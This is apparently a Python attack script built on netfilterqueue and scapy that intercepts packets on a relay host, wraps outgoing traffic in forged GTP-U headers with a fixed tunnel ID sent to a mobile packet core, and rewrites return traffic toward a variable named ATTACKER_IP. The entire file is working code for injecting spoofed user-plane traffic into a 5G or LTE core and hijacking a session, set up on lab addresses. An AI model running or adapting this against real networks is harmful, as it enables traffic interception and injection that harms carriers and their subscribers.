import netfilterqueue
import struct
import ctypes
from scapy.all import *
from scapy.layers.http import *

# Create a netfilter queue object
nfqueue = netfilterqueue.NetfilterQueue()

TEID = 3
MY_IP = "192.168.56.130"
GTP_DST_IP = "192.168.56.120"
ATTACKER_IP = "192.168.56.140"
GTP_TYPE = 255
GTP_DST_PORT = 2152

def make_gtp_packet(payload):
    # Create a GTP header with the appropriate fields
    gtp_header = Raw(b"\x30" + bytes([GTP_TYPE]) + struct.pack(">H", len(payload)) + struct.pack(">I", TEID))
    # Add the payload as the payload of the GTP header
    gtp_packet = gtp_header / payload
    # Create an outer IP header with the outer source and destination IP addresses
    outer_ip_header = IP(src=MY_IP, dst=GTP_DST_IP)

    # Create an outer UDP header
    # Even if each GTP pkt is sent from different random source ports, packet-core
    # faithfully forwards them all to gNB, and connection succeeds.
    #outer_udp_header = UDP(dport=GTP_DST_PORT, sport=RandNum(1024, 65535))

    #For now use 2152 as dst and src
    outer_udp_header = UDP(dport=GTP_DST_PORT, sport=GTP_DST_PORT)

    # Add the GTP packet as the payload of the outer UDP header
    outer_udp_packet = outer_udp_header / gtp_packet

    # Add the outer IP header as the layer before the outer UDP packet
    final_packet = outer_ip_header / outer_udp_packet

    # Return the GTP packet
    return final_packet

# Define a callback function to process the packets
def process_packet(packet):
 # Get the raw data of the packet
 data = packet.get_payload()
 # Extract the IP header from the data (first 20 bytes)
 ip_header = data[:20]
 # Unpack the IP header according to the format
 ip_header_fields = struct.unpack("!BBHHHBBH4s4s", ip_header)
 # Get the source IP address from the header fields (9th element)
 source_ip = ip_header_fields[8]
 dest_ip = ip_header_fields[9]
 tot_len = ip_header_fields[2]
 # Convert the source IP address from binary to dotted decimal format
 source_ip = socket.inet_ntoa(source_ip)
 dest_ip = socket.inet_ntoa(dest_ip)

 # Calculate the IP header length from the first byte of the IP header
 ip_header_length = (ip_header_fields[0] & 0x0F) * 4
 dst_ip = socket.inet_ntoa(ip_header_fields[9])

 pkt = IP(data)

 if dst_ip != "10.45.0.2":
     print(f"S2C")
     pkt.dst = ATTACKER_IP
     if TCP in pkt:
            del pkt[TCP].chksum
     elif UDP in pkt:
            del pkt[UDP].chksum
     del pkt.chksum
     tx_sock.sendto(bytes(pkt), (ATTACKER_IP, 0))
     packet.accept()
 else:
     print(f"C2S")
     pkt.src = MY_IP
     del pkt.chksum
     del pkt[TCP].chksum
     gtp_packet = make_gtp_packet(pkt)
     tx_sock.sendto(bytes(gtp_packet), (GTP_DST_IP, 0))
     #print(gtp_packet.show())
     packet.drop()

# Bind the queue object to queue number 0
nfqueue.bind(1, process_packet)

tx_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)

# Run the queue object
try:
 print("Ready!")
 nfqueue.run()
except KeyboardInterrupt:
 print("Stopping...")
 nfqueue.unbind()
